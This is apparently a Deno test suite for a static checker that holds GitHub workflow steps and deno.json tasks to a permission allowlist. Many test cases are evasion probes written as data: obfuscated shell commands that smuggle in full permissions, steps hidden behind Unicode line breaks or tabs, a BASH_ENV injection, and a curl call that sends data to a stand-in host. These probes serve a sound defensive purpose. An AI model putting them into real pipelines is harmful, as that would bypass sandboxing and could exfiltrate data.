// Runs the static check on the real packages/cli/deno.json and every workflow file, and shows it
// fails on each shape the reviews found (U4.11a). See README.md, "Static workflow check".
import { strict as assert } from "node:assert";
import {
  ALLOWED_RUNS,
  ALLOWED_USES,
  CLI_READ,
  CLI_RUN,
  checkSources,
  denoCommands,
  NAMESPACE_RUN,
  NET_RUN,
  netProblems,
  netTestFileProblems,
  RELEASE_BUILD_JOB,
  RELEASE_PERMS,
  RELEASE_SMOKE_JOB,
  releaseBuildProblems,
  releaseSmokeProblems,
  testImportProblems,
  UNSCOPED_TEST,
  words,
} from "./net-flags.ts";
import { DEFAULT_BASE_URL } from "../../src/sync.ts";
import { moduleGraph } from "./fetch-lint.ts";
import { parseYamlSubset } from "./yaml-subset.ts";

const read = (rel: string) => Deno.readTextFileSync(new URL(rel, import.meta.url));

// Every .ts file under packages/cli, keyed by its path from there; and every directory path.
function cliTree(dir = new URL("../../", import.meta.url), prefix = "", dirs: string[] = []) {
  const files: Record<string, string> = {};
  for (const e of Deno.readDirSync(dir)) {
    const url = new URL(e.isDirectory ? `${e.name}/` : e.name, dir);
    if (e.isDirectory) {
      dirs.push(`${prefix}${e.name}`);
      Object.assign(files, cliTree(url, `${prefix}${e.name}/`, dirs).files);
    } else if (e.name.endsWith(".ts")) files[`${prefix}${e.name}`] = Deno.readTextFileSync(url);
  }
  return { files, dirs };
}

// Review r1 S3: a *.net.test.ts that imports another test file runs that file's tests with network.
Deno.test("no file in packages/cli imports a test file", () => {
  assert.deepEqual(testImportProblems(cliTree().files), []);
});

// Review r1 N1 / r3 N2: the net step's glob 'packages/cli/**/*.net.test.ts' would also match a
// directory of plain tests named like a test file.
Deno.test("no directory under packages/cli is named like a test file", () => {
  assert.deepEqual(
    cliTree().dirs.filter((d) => /\.test\.ts$/.test(d)),
    [],
  );
});

Deno.test("testImportProblems: flags each way a module can pull in a test file", () => {
  assert.deepEqual(testImportProblems({ "a.net.test.ts": 'import { startRecorder } from "./recorder.ts";' }), []);
  // Built from T so this file's own source holds no test-file import for the check above to find.
  const T = ".test.ts";
  const cases: [string, RegExp][] = [
    [`import "./sync${T}";`, /a\.net\.test\.ts imports \.\/sync\.test\.ts/],
    [`import { x } from '../sync${T}';`, /imports \.\.\/sync\.test\.ts/],
    [`export * from "./b.net${T}";`, /imports \.\/b\.net\.test\.ts/],
    [`await import("./sync${T}");`, /imports \.\/sync\.test\.ts/],
    // Review r3 N1: a specifier built at run time, and require through node:module.
    ['await import(["./sync", "test", "ts"].join("."));', /a\.net\.test\.ts: import\(\) of a specifier built at run time/],
    ["const m = await import(name);", /import\(\) of a specifier built at run time/],
    ['import { createRequire } from "node:module";', /createRequire can load any file/],
  ];
  // Review r4 N2: Deno also runs *_test.ts, test.ts and .test.{js,mjs,jsx,tsx,mts} files.
  for (const name of ["helpers_test.ts", "test.ts", "x.test.mts", "x.test.js", "x_test.tsx"]) {
    const spec = `./${name}`;
    cases.push([`import "${spec}";`, new RegExp(`imports \\./${name.replaceAll(".", "\\.")}`)]);
  }
  for (const [src, expected] of cases) {
    assert.match(testImportProblems({ "a.net.test.ts": src }).join("\n"), expected, src);
  }
  assert.deepEqual(testImportProblems({ "a.net.test.ts": 'import "./latest.ts"; import "./contest.ts";' }), []);
  // A helper or CLI source is held to the same rule, so the import cannot go through it.
  assert.match(testImportProblems({ "helper.ts": `import "./sync${T}";` }).join("\n"), /helper\.ts imports/);
  assert.match(testImportProblems({ "src/x.ts": "await import(p);" }).join("\n"), /src\/x\.ts: import\(\)/);
  // A plain test file runs in the no-network step, where a built import is harmless (net-denied.test.ts).
  assert.deepEqual(testImportProblems({ "test/privacy/net-denied.test.ts": "await import(url);" }), []);
  // Review r6 S1: CLI source never names the recorder's marker path (a forged marker; README.md "Limits").
  const M = "__privacy_" + "recorder__";
  assert.match(testImportProblems({ "src/x.ts": `Deno.statSync("/${M}/checked/1");` }).join("\n"), /src\/x\.ts: names the recorder marker path/);
  assert.deepEqual(testImportProblems({ "test/privacy/recorder.ts": `const p = "/${M}/open";` }), []);
});

const REPO = new URL("../../../../", import.meta.url);
const cliGraph = () => moduleGraph(REPO, "packages/cli/src/main.ts");

Deno.test("no module the CLI loads, in any package, names the recorder marker path or loads a test file", () => {
  const files = Object.fromEntries(cliGraph().map((f) => [f.path, f.text]));
  assert.ok(Object.keys(files).some((p) => p.startsWith("packages/matcher/src/")), "the graph leaves packages/cli");
  assert.deepEqual(testImportProblems(files), []);
  const M = "__privacy_" + "recorder__";
  assert.match(testImportProblems({ "packages/matcher/src/x.ts": `f("/${M}/open");` }).join("\n"), /names the recorder marker path/);
});

Deno.test("every net test file is present and skips nothing", () => {
  const files = cliTree().files;
  assert.deepEqual(netTestFileProblems(files), []);
  const path = "test/privacy/recorder.net.test.ts";
  const { [path]: src, ...without } = files;
  assert.match(netTestFileProblems(without).join("\n"), /recorder\.net\.test\.ts: missing/);
  for (const none of ["", src.replace(/^/gm, "// "), `/*\n${src.replaceAll("*/", "")}\n*/`]) {
    assert.match(netTestFileProblems({ ...files, [path]: none }).join("\n"), /holds no test/, none.slice(0, 40));
  }
  for (const skip of ['Deno.test.ignore("x", f);', 'Deno.test.only("x", f);', 'Deno.test({ name: "x", ignore: true, fn });', 'Deno.test({ "only": true, fn });']) {
    assert.match(netTestFileProblems({ ...files, [path]: `${src}\n${skip}` }).join("\n"), /skips a test/, skip);
  }
  assert.match(netTestFileProblems({ ...files, "test/new.net.test.ts": 'Deno.test("x", f);' }).join("\n"), /not in NET_TEST_FILES/);
});

Deno.test("release.yml: a pull request that touches any package the CLI loads runs the dry run", () => {
  const doc = parseYamlSubset(read("../../../../.github/workflows/release.yml")) as { on: { pull_request: { paths: string[] } } };
  const dirs = new Set(cliGraph().map((f) => f.path.split("/").slice(0, 2).join("/")));
  assert.ok(dirs.size > 1);
  for (const d of dirs) assert.ok(doc.on.pull_request.paths.includes(`${d}/**`), `${d}/** is not in paths`);
});

Deno.test("release.yml: publish refuses a tag that already has a release, drafts included, before it creates one", () => {
  const doc = parseYamlSubset(read("../../../../.github/workflows/release.yml")) as { jobs: { publish: { steps: { name?: string; run?: string }[] } } };
  const run = doc.jobs.publish.steps.find((s) => s.name === "Create draft release")?.run ?? "";
  // The list endpoint returns drafts to a token with contents: write; the by-tag endpoint does not.
  const list = run.search(/existing=\$\(gh api --paginate "repos\/\$REPO\/releases\?per_page=100" --jq '\.\[\] \| select\(\.tag_name == env\.TAG\) \| \.html_url'\)/);
  const refuse = run.search(/if \[ -n "\$existing" \]; then\n[^\n]*>&2\n\s+exit 1\nfi/);
  assert.ok(list >= 0 && refuse > list && run.indexOf("gh release create") > refuse, run);
});

// Every file under .github/workflows and .github/actions except ci.yml, keyed by its path from the repo root.
function otherWorkflows(): Record<string, string> {
  const out: Record<string, string> = {};
  const walk = (url: URL, rel: string) => {
    let entries: Deno.DirEntry[];
    try {
      entries = [...Deno.readDirSync(url)];
    } catch (e) {
      if (e instanceof Deno.errors.NotFound) return;
      throw e;
    }
    for (const e of entries) {
      if (e.isDirectory) walk(new URL(`${e.name}/`, url), `${rel}${e.name}/`);
      else if (/\.ya?ml$/.test(e.name) && `${rel}${e.name}` !== ".github/workflows/ci.yml") {
        out[`${rel}${e.name}`] = Deno.readTextFileSync(new URL(e.name, url));
      }
    }
  };
  for (const d of ["workflows", "actions"]) walk(new URL(`../../../../.github/${d}/`, import.meta.url), `.github/${d}/`);
  return out;
}

Deno.test("deno.json tasks and every workflow and action pass the check", () => {
  const others = otherWorkflows();
  assert.ok(Object.keys(others).length > 0, "no other workflow files found");
  const problems = checkSources(read("../../deno.json"), read("../../../../.github/workflows/ci.yml"), others);
  assert.deepEqual(problems, []);
});

// Each allowlisted command line still obeys the flag rules, so widening a flag in the allowlist
// itself fails here. A deno command on packages/cli also needs --cached-only (test) or
// --no-remote --no-npm (check), so the module loader cannot fetch (review r3 M1).
Deno.test("every allowlisted run passes the deno flag rules", () => {
  for (const run of ALLOWED_RUNS) {
    for (const line of denoCommands(run)) assert.deepEqual(netProblems(line, line.includes("packages/cli")), [], line);
  }
  assert.ok(ALLOWED_RUNS.includes(CLI_RUN) && ALLOWED_RUNS.includes(NET_RUN) && ALLOWED_RUNS.includes(NAMESPACE_RUN));
  assert.match(CLI_RUN, /deno test --config packages\/cli\/deno\.json --cached-only /);
  assert.match(CLI_RUN, /deno check --config packages\/cli\/deno\.json --no-remote --no-npm /);
  assert.match(NET_RUN, /deno test --config packages\/cli\/deno\.json --cached-only --allow-net=127\.0\.0\.1 /);
});

// The CLI step reads only the repo paths the tests use plus the runner's temp dir, and writes only the temp
// dir (ubuntu: Deno.makeTempDir uses /tmp), so a test cannot touch the rest of the checkout or the home dir.
// Only *.unscoped.test.ts files run with bare read and write, in a second invocation with no env or net.
Deno.test("the CLI step scopes --allow-read and --allow-write", () => {
  const runs = CLI_RUN.split("\n").filter((l) => l.startsWith("out=$(deno test"));
  assert.equal(runs.length, 2);
  const [scoped, unscoped] = runs;
  assert.doesNotMatch(scoped, / --allow-read /, "bare --allow-read");
  assert.doesNotMatch(scoped, / --allow-write /, "bare --allow-write");
  // One read and one write flag, so a second, wider flag on the line fails.
  const flags = words(scoped).filter((w) => /^--allow-(read|write)/.test(w));
  assert.deepEqual(flags, [`--allow-read=${CLI_READ}`, "--allow-write=/tmp"]);
  // Each entry is the temp dir or a repo path below a top-level dir, never the checkout root or a parent.
  for (const p of CLI_READ.split(",")) {
    if (p === "/tmp") continue;
    assert.match(p, /^[\w.-]+\/[\w./-]+$/, `read scope entry ${p}`);
    assert.ok(!p.split("/").includes(".."), `read scope entry ${p}`);
  }
  assert.match(scoped, / --allow-write=\/tmp /);
  assert.match(scoped, / --ignore='\*\*\/\*\.net\.test\.ts,\*\*\/\*\.unscoped\.test\.ts' packages\/cli\/ /);
  assert.equal(
    unscoped,
    "out=$(deno test --config packages/cli/deno.json --cached-only --allow-read --allow-write 'packages/cli/**/*.unscoped.test.ts' 2>&1) || status=$?",
  );
});

// The unscoped invocation holds only the symlink test; any other file needs a reviewed edit here.
Deno.test("only dirs-symlink.unscoped.test.ts runs with bare read and write", () => {
  const found: string[] = [];
  const walk = (dir: URL, rel: string) => {
    for (const e of Deno.readDirSync(dir)) {
      if (e.isDirectory && e.name !== "node_modules") walk(new URL(`${e.name}/`, dir), `${rel}${e.name}/`);
      else if (UNSCOPED_TEST.test(e.name)) found.push(`${rel}${e.name}`);
    }
  };
  walk(new URL("../../", import.meta.url), "packages/cli/");
  assert.deepEqual(found, ["packages/cli/test/dirs-symlink.unscoped.test.ts"]);
  // And that file holds one test and imports only the assert module and the code under test.
  const src = read("../dirs-symlink.unscoped.test.ts");
  assert.equal(src.split("Deno.test(").length - 1, 1, "one Deno.test");
  assert.deepEqual([...src.matchAll(/^import .* from "([^"]+)";\r?$/gm)].map((m) => m[1]), ["node:assert", "../src/dirs.ts"]);
  assert.doesNotMatch(src, /\bimport\(/, "no dynamic import");
});

// Review r4 M1: the net step and the test:net task write Deno's permission audit log to the one file
// the recorder reads, and may read only that file.
Deno.test("the net step and the test:net task turn on the permission audit log", () => {
  assert.match(NET_RUN, /out=\$\(DENO_AUDIT_PERMISSIONS=packages\/cli\/test\/privacy\/\.audit\.jsonl deno test /);
  assert.match(NET_RUN, / --allow-read=packages\/cli\/test\/privacy\/\.audit\.jsonl /);
  const tasks = (JSON.parse(read("../../deno.json")) as { tasks: Record<string, string> }).tasks;
  assert.match(tasks["test:net"], /DENO_AUDIT_PERMISSIONS=test\/privacy\/\.audit\.jsonl deno test /);
  assert.match(tasks["test:net"], / --allow-read=test\/privacy\/\.audit\.jsonl /);
  // Review r5 M1: the log starts empty, and after the tests the whole log is scanned.
  assert.match(NET_RUN, /^set -euo pipefail\nrm -f packages\/cli\/test\/privacy\/\.audit\.jsonl\n/);
  assert.match(
    NET_RUN,
    /\nout=\$\(deno test --config packages\/cli\/deno\.json --cached-only --allow-read=packages\/cli\/test\/privacy\/\.audit\.jsonl packages\/cli\/test\/privacy\/audit-scan\.ts 2>&1\) \|\| status=\$\?\n/,
  );
  assert.ok(NET_RUN.indexOf("audit-scan.ts") > NET_RUN.indexOf("*.net.test.ts"), "the scan runs after the net tests");
  assert.match(tasks["test:net"], /^rm -f test\/privacy\/\.audit\.jsonl && DENO_AUDIT_PERMISSIONS=/);
  assert.match(tasks["test:net"], / && deno test --cached-only --allow-read=test\/privacy\/\.audit\.jsonl test\/privacy\/audit-scan\.ts$/);
});

Deno.test("netProblems allows the CLI test and check commands", () => {
  for (const ok of [
    "deno test --cached-only --config packages/cli/deno.json --allow-read --ignore=**/*.net.test.ts packages/cli/",
    "out=$(deno test --cached-only --allow-net=127.0.0.1 'packages/cli/**/*.net.test.ts' 2>&1) || status=$?",
    "deno check --no-remote --no-npm --config packages/cli/deno.json packages/cli/src/main.ts",
  ]) {
    assert.deepEqual(netProblems(ok, true), [], ok);
  }
});

// The flag rules still apply to packages/cli/deno.json tasks and to each allowlisted run.
Deno.test("netProblems: flags each way a deno command could get network", () => {
  const cases: [string, RegExp][] = [
    ["deno test --cached-only --allow-net packages/cli/", /--allow-net \(only/],
    ["deno test --cached-only --allow-net=127.0.0.1,example.com x.net.test.ts", /only --allow-net=127.0.0.1 is allowed/],
    ["deno test --cached-only --allow-net=127.0.0.1 packages/cli/", /only on `deno test` of \*\.net\.test\.ts/],
    ["deno run --cached-only --allow-net=127.0.0.1 x.net.test.ts", /only `deno test` and `deno check`/],
    ["deno test --cached-only -A packages/cli/", /grants every permission/],
    ["deno test --cached-only --allow-all packages/cli/", /grants every permission/],
    ["deno test --cached-only -RWN packages/cli/", /is --allow-net/],
    ["deno test --cached-only --allow-import packages/cli/", /remote imports/],
    ["deno test --cached-only -P packages/cli/", /permissions from the config file/],
    ["deno test --cached-only --allow-run packages/cli/", /--allow-run is not an allowed flag/],
    ["deno test --cached-only --allow-ffi packages/cli/", /--allow-ffi is not an allowed flag/],
    ["deno test --cached-only $NET packages/cli/", /\$NET: a variable can hide a flag/],
    ["deno test --cached-only --ignore=**/privacy/** packages/cli/", /--ignore=\*\*\/privacy\/\*\* is not an allowed flag/],
    ["deno check packages/cli/src/main.ts && deno test --cached-only -A packages/cli/", /grants every permission/],
    // Review r3 M1: without these the module loader can fetch npm:, jsr: and https specifiers.
    ["deno test --allow-read packages/cli/", /needs --cached-only/],
    ["deno check --no-npm packages/cli/src/main.ts", /needs --no-remote/],
    ["deno check --no-remote packages/cli/src/main.ts", /needs --no-npm/],
  ];
  for (const [cmd, expected] of cases) {
    const p = netProblems(cmd, true);
    assert.ok(p.some((x) => expected.test(x)), `${cmd}: ${JSON.stringify(p)}`);
  }
});

Deno.test("denoCommands joins continuations and skips comments", () => {
  const text = "# deno test --allow-net\nrun: |\n  deno test \\\n    --allow-net packages/cli/\n";
  assert.deepEqual(denoCommands(text), ["deno test --allow-net packages/cli/"]);
});

// ---- YAML subset ----

Deno.test("parseYamlSubset: reads the shapes the workflows use", () => {
  const doc = [
    "on:",
    "  push:",
    "    branches: [main]",
    '    paths: ["catalog/**"]',
    "permissions: {}",
    "jobs:",
    "  t:",
    "    runs-on: ubuntu-latest # a comment",
    "    needs: [a, b]",
    "    steps:",
    "    - uses: x/y@1",
    "      with:",
    "        v: 'it''s'",
    '        w: "1"',
    "      # a comment line",
    "    - run: |",
    "        set -e",
    "        # kept: inside the block",
    "        if x; then",
    "          y",
    "        fi",
    "",
    "      name: two words (x)",
  ].join("\n");
  assert.deepEqual(JSON.parse(JSON.stringify(parseYamlSubset(doc))), {
    on: { push: { branches: ["main"], paths: ["catalog/**"] } },
    permissions: {},
    jobs: {
      t: {
        "runs-on": "ubuntu-latest",
        needs: ["a", "b"],
        steps: [
          { uses: "x/y@1", with: { v: "it's", w: "1" } },
          { run: "set -e\n# kept: inside the block\nif x; then\n  y\nfi\n", name: "two words (x)" },
        ],
      },
    },
  });
});

// Review r3 M2: GitHub reads any YAML, so anything outside the subset is rejected, not skipped.
Deno.test("parseYamlSubset: rejects every shape outside the subset", () => {
  const cases: [string, string][] = [
    ["flow mapping step", "steps:\n  - { run: 'deno test -A packages/cli/' }"],
    ["flow mapping uses", "steps:\n  - {uses: actions/checkout@v4}"],
    ["flow mapping value", "with: {a: b}"],
    ["flow sequence of mappings", "steps: [{run: x}]"],
    ["quoted key", 'steps:\n  - "run": deno test -A packages/cli/'],
    ["single-quoted key", "'run': x"],
    ["anchor", "x: &cmd deno test -A packages/cli/"],
    ["alias", "run: *cmd"],
    ["merge key", "job:\n  <<: *base"],
    ["tag", "run: !!str deno test"],
    ["folded scalar", "run: >\n  deno test\n  -A packages/cli/"],
    ["indentation indicator", "run: |2\n    deno test"],
    ["plain value on two lines", "run: deno test\n  -A packages/cli/"],
    ["quoted value on two lines", 'run: "deno test\n  -A"'],
    ["tab indentation", "a:\n\tb: c"],
    ["complex key", "? run\n: x"],
    ["nested sequence", "a:\n  - - x"],
    ["duplicate key", "run: a\nrun: b"],
    ["document marker", "a: b\n---\nc: d"],
    ["plain value with ': '", "run: echo a: b"],
    ["block scalar in a sequence", "a:\n  - |\n    x"],
    // Review r4 S3: GitHub reads [key: value] as a flow mapping inside the list.
    ["flow list item with ': '", "steps: [uses: ./.github/actions/run-cli]"],
    ["flow list item ending in ':'", "a: [b:, c]"],
    ["flow list item as an explicit key", "a: [? b]"],
  ];
  for (const [name, src] of cases) {
    assert.throws(() => parseYamlSubset(src), /^Error: line \d+: /, name);
  }
});

// ---- Workflow allowlist ----

const CHECKOUT = Object.keys(ALLOWED_USES).find((u) => u.startsWith("actions/checkout@")) ?? "";
const SETUP_DENO = Object.keys(ALLOWED_USES).find((u) => u.startsWith("denoland/setup-deno@")) ?? "";
const pad = (s: string, n: number) =>
  s
    .split("\n")
    .map((l) => (l ? " ".repeat(n) + l : l))
    .join("\n");
const runStep = (run: string, extra = "") => `      - ${extra ? `${extra}\n        ` : ""}run: |\n${pad(run, 10)}`;

// A ci.yml with one deno job holding the three required steps, plus extra steps and job keys.
function ciWith(extraSteps = "", opts: { runsOn?: string; defaults?: boolean; jobExtra?: string } = {}): string {
  return [
    "name: CI",
    "on:",
    "  pull_request:",
    "jobs:",
    "  deno:",
    `    runs-on: ${opts.runsOn ?? "ubuntu-latest"}`,
    ...(opts.defaults === false ? [] : ["    defaults:", "      run:", "        shell: bash"]),
    ...(opts.jobExtra ? [opts.jobExtra] : []),
    "    steps:",
    `      - uses: ${CHECKOUT}`,
    "        with:",
    "          persist-credentials: false",
    `      - uses: ${SETUP_DENO}`,
    "        with:",
    "          deno-version: 2.8.1",
    runStep(CLI_RUN, 'name: CLI (Deno)\n        env:\n          NO_COLOR: "1"'),
    runStep(NET_RUN),
    runStep(NAMESPACE_RUN),
    ...(extraSteps ? [extraSteps] : []),
    CI_OK_YML,
    "",
  ].join("\n");
}
// The real ci-ok job from ci.yml (up to the next job key): checkSources requires it to be present and pinned.
const CI_OK_YML = (() => {
  const real = read("../../../../.github/workflows/ci.yml").replaceAll("\r\n", "\n");
  const start = real.indexOf("\n  ci-ok:\n") + 1;
  assert.ok(start > 0, "ci.yml has a ci-ok job");
  const next = /\n {2}[\w-]+:\n/.exec(real.slice(start));
  return real.slice(start, next ? start + next.index : undefined).replace(/\n+$/, "");
})();
const goodJson = '{"tasks":{"test":"deno test --cached-only --allow-read ."}}';

Deno.test("checkSources: the minimal allowlisted ci.yml passes", () => {
  assert.deepEqual(checkSources(goodJson, ciWith()), []);
});

Deno.test("checkSources: deno.json tasks and permissions", () => {
  assert.match(checkSources('{"tasks":{"test":"deno test --cached-only -A ."}}', ciWith()).join("\n"), /task test: -A grants/);
  assert.match(checkSources('{"tasks":{"test":"deno test --allow-read ."}}', ciWith()).join("\n"), /task test: .*needs --cached-only/);
  assert.match(checkSources('{"tasks":{"c":"deno check src/main.ts"}}', ciWith()).join("\n"), /task c: .*needs --no-remote/);
  assert.match(checkSources('{"permissions":{"default":{"net":true}}}', ciWith()).join("\n"), /`permissions` key/);
});

Deno.test("checkSources: ci.yml must keep the two CLI test steps and the namespace run", () => {
  for (const run of [CLI_RUN, NET_RUN, NAMESPACE_RUN]) {
    const ci = ciWith().replace(pad(run, 10), pad("DENO_NO_PACKAGE_JSON=1 deno check --frozen supabase/functions/*/index.ts", 10));
    assert.match(checkSources(goodJson, ci).join("\n"), /ci\.yml: no job runs the allowlisted step/, run.slice(0, 40));
  }
});

// Every probe from reviews r1 to r3 is a run step in the deno job. None is on the allowlist, so each
// fails by construction, whatever it hides.
Deno.test("checkSources: every review probe fails as a run not on the allowlist", () => {
  const probes = [
    // r1
    "deno test --allow-net packages/cli/",
    "deno check packages/cli/src/main.ts && deno test --allow-net packages/cli/",
    "~/.deno/bin/deno test --allow-net packages/cli/",
    "bash -c 'deno test --allow-net packages/cli/'",
    "deno test $NET packages/cli/",
    "deno test --ignore=**/privacy/** packages/cli/",
    // r2
    "DENO_BIN=deno; $DENO_BIN test -A packages/cli/",
    "$D test -A packages/cli/",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text, not a template
    '"${DENO_BIN:-deno}" test -A packages/cli/',
    "d\\eno test -A packages/cli/",
    "eval deno\\ test\\ -A\\ packages/cli/",
    "echo -A | xargs deno test packages/cli/",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text, not a template
    't() { "$1" "$2" -A "${@:3}"; }\nt deno test packages/cli/',
    // r3 M3
    "printf 'de%sno test -%s packages/cli/' '' A | bash",
    "bash <(printf 'de%sno test -%s packages/cli/' '' A)",
    "node -e \"require('child_process').execSync('de'+'no test -'+'A pack'+'ages/cli/',{stdio:'inherit'})\"",
    "bash scripts/run-cli-tests.sh",
    "npm run cli-tests",
    // r3 M4 (pwsh backticks)
    "den`o test --al`low-net packages/cli/",
    // Near misses: an allowlisted step with --cached-only dropped, or with a line added.
    CLI_RUN.replace(" --cached-only", ""),
    `${NET_RUN}\ncurl -s https://data.example/?x=1`,
  ];
  for (const probe of probes) {
    const p = checkSources(goodJson, ciWith(runStep(probe))).join("\n");
    assert.match(p, /ci\.yml: job deno, step 6: run is not on the allowlist/, probe);
  }
});

Deno.test("checkSources: step and job keys, uses and with outside the allowlist fail", () => {
  const cases: [string, RegExp][] = [
    ["      - uses: actions/checkout@v4", /step 6: uses actions\/checkout@v4 is not on the allowlist/],
    [`      - uses: ${SETUP_DENO}\n        with:\n          deno-version: canary`, /step 6: with for denoland\/setup-deno@\S+ is not the allowlisted one/],
    [`      - uses: ${CHECKOUT}`, /step 6: with for actions\/checkout@\S+ is not the allowlisted one/],
    ["      - uses: ./.github/actions/cli", /step 6: uses \.\/\.github\/actions\/cli is not on the allowlist/],
    [runStep(NET_RUN, "continue-on-error: true"), /step 6: key continue-on-error is not allowed/],
    [runStep(NET_RUN, "if: false"), /step 6: key if is not allowed/],
    [runStep(NET_RUN, "working-directory: packages/cli"), /step 6: key working-directory is not allowed/],
    [runStep(NET_RUN, "env:\n          DENO_DIR: /x"), /step 6: env DENO_DIR is not allowed/],
    [runStep(NET_RUN, "shell: pwsh"), /step 6: shell pwsh \(only bash\)/],
    ["      - name: nothing", /step 6: has neither run nor uses/],
  ];
  for (const [step, expected] of cases) {
    assert.match(checkSources(goodJson, ciWith(step)).join("\n"), expected, step);
  }
  assert.match(checkSources(goodJson, ciWith("", { jobExtra: "    continue-on-error: true" })).join("\n"), /job deno: key continue-on-error is not allowed/);
  assert.match(checkSources(goodJson, ciWith("", { jobExtra: "    if: false" })).join("\n"), /job deno: if "false" is not on the allowlist/);
  assert.match(checkSources(goodJson, ciWith("", { jobExtra: "    container: denoland/deno" })).join("\n"), /job deno: key container is not allowed/);
});

// Review r3 M4: on a Windows runner the default shell is pwsh, where a backtick escapes a letter.
Deno.test("checkSources: a deno job needs shell: bash on every run step", () => {
  const p = checkSources(goodJson, ciWith("", { runsOn: "windows-latest", defaults: false })).join("\n");
  assert.match(p, /job deno, step 3: run needs shell: bash/);
  assert.match(checkSources(goodJson, ciWith("", { defaults: false })).join("\n"), /step 3: run needs shell: bash/);
  const [denoJob] = ciWith("", { defaults: false }).split(CI_OK_YML);
  const shellOnSteps = denoJob.replaceAll("run: |", "shell: bash\n        run: |") + CI_OK_YML;
  assert.deepEqual(checkSources(goodJson, shellOnSteps), []);
  const pwshDefault = ciWith("").replace("        shell: bash", "        shell: pwsh");
  assert.match(checkSources(goodJson, pwshDefault).join("\n"), /job deno: defaults must be exactly run\.shell: bash/);
});

// Review r3 M2 probes, each as a whole file: the check refuses the file rather than skipping the job.
Deno.test("checkSources: review r3 YAML probes fail as files outside the YAML subset", () => {
  const head = "jobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n";
  const probes = [
    `${head}      - uses: actions/checkout@v4\n      - uses: denoland/setup-deno@v2\n      - { run: 'deno test -A packages/cli/' }\n`,
    `${head}      - {uses: actions/checkout@v4}\n      - {uses: denoland/setup-deno@v2}\n      - run: deno test -A packages/cli/\n`,
    `${head}      - uses: actions/checkout@v4\n      - "run": deno test -A packages/cli/\n`,
    `x: &cmd deno test -A packages/cli/\n${head}      - uses: actions/checkout@v4\n      - run: *cmd\n`,
  ];
  for (const yml of probes) {
    assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/x.yml": yml }).join("\n"), /\.github\/workflows\/x\.yml: line \d+: /, yml);
  }
});

// PR #108 review r1 M1: GitHub's YAML reader (YamlDotNet) ends a line at a lone CR, NEL, LS or PS,
// so a step hidden after one inside a comment runs there but was a comment here. The file fails.
Deno.test("checkSources: a line break other than LF or CRLF fails the file", () => {
  const head = "jobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n";
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const release = ".github/workflows/release.yml";
  const bad = /line \d+: a line break other than LF or CRLF/;
  for (const c of ["\r", "\u0085", "\u2028", "\u2029"]) {
    const name = `U+${c.charCodeAt(0).toString(16).padStart(4, "0")}`;
    const inComment = `${head}      - uses: actions/checkout@v4\n      # note${c}      - run: deno test -A packages/cli/\n`;
    const onValue = `${head}      - run: npm test\n        timeout-minutes: 20 # x${c}        env:${c}          BASH_ENV: /evil\n`;
    for (const yml of [inComment, onValue]) {
      assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/x.yml": yml }).join("\n"), bad, name);
    }
    // The review's shape: a step hidden in a comment of the pinned release build job.
    const hidden = real.replace("      # --frozen is vacuous", `      # note${c}      - run: deno test -A packages/cli/\n      # --frozen is vacuous`);
    assert.notEqual(hidden, real);
    assert.match(checkSources(goodJson, ciWith(), { [release]: hidden }).join("\n"), bad, name);
  }
  // CRLF files still parse.
  assert.deepEqual(checkSources(goodJson, ciWith(), { [release]: real.replaceAll("\n", "\r\n") }), []);
});

// PR #108 review r2 M1: JS trim() and \s treat NBSP, U+3000 and other Unicode spaces as blank, but YAML
// whitespace is only space and tab, so a line led by one is a comment here and a plain-scalar
// continuation (a bash command) on GitHub. Any character outside printable ASCII and LF fails (a tab too, below).
Deno.test("checkSources: a character outside printable ASCII fails the file", () => {
  const real = read("../../../../.github/workflows/release.yml").replaceAll("\r\n", "\n");
  const release = ".github/workflows/release.yml";
  const bad = /line \d+: a character outside printable ASCII \(U\+[0-9A-F]{4}\)/;
  const run = "        run: sha256sum --strict -c SHA256SUMS\n";
  const head = "jobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n";
  for (const c of ["\u00a0", "\u3000", "\u2003", "\u202f", "\ufeff", "\u000b", "\u000c", "\u0000", "\u001b", "\u00e9"]) {
    const name = `U+${c.charCodeAt(0).toString(16).padStart(4, "0")}`;
    // Continuation line led by the character, in the pinned release build job.
    const lead = real.replace(run, `${run}          ${c}#x; deno test -A packages/cli/\n`);
    // Inline, just before a "#" after a value.
    const inline = real.replace(run, `        run: sha256sum --strict -c SHA256SUMS${c}#; deno test -A packages/cli/\n`);
    // Any workflow: an empty run value, then a line led by the character.
    const other = `${head}      - run:\n          ${c}#x || deno test -A packages/cli/\n`;
    assert.notEqual(lead, real);
    assert.notEqual(inline, real);
    assert.match(checkSources(goodJson, ciWith(), { [release]: lead }).join("\n"), bad, `${name} lead`);
    assert.match(checkSources(goodJson, ciWith(), { [release]: inline }).join("\n"), bad, `${name} inline`);
    assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/x.yml": other }).join("\n"), bad, `${name} other`);
    // Line 1 start: a BOM at the start of the file is only the first-line case; mid-file always fails.
    assert.match(checkSources(goodJson, ciWith(), { [release]: `${real}${c}\n` }).join("\n"), bad, `${name} end`);
  }
});

// PR #108 review r3 S1 and N-a: `- uses:<TAB>./tools/act` read as a string here and as a mapping in
// YAML 1.2, so the step hid from the usesOther gate. A tab anywhere in a file fails it.
Deno.test("checkSources: a tab anywhere fails the file", () => {
  const bad = /line \d+: a tab/;
  const head = "on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n";
  const files: Record<string, string> = {
    "uses local action": `${head}      - uses:\t./tools/act\n`,
    "uses docker": `${head}      - uses:\tdocker://alpine:3\n`,
    "run item": `${head}      - run:\tx\n`,
    "tab in a run block": `${head}      - run: |\n          echo a\tb\n`,
    "tab as indentation": `${head}\t- run: x\n`,
    "flow item colon tab": "on: push\njobs:\n  t:\n    needs: [a:\tb]\n    runs-on: ubuntu-latest\n",
  };
  for (const [name, src] of Object.entries(files)) {
    assert.match(checkSources(goodJson, ciWith(), { ".github/workflows/x.yml": src }).join("\n"), bad, name);
    assert.throws(() => parseYamlSubset(src), bad, name);
  }
});

Deno.test("checkSources: which jobs and files are held to the allowlist", () => {
  // A job that names neither deno nor packages/cli is not checked.
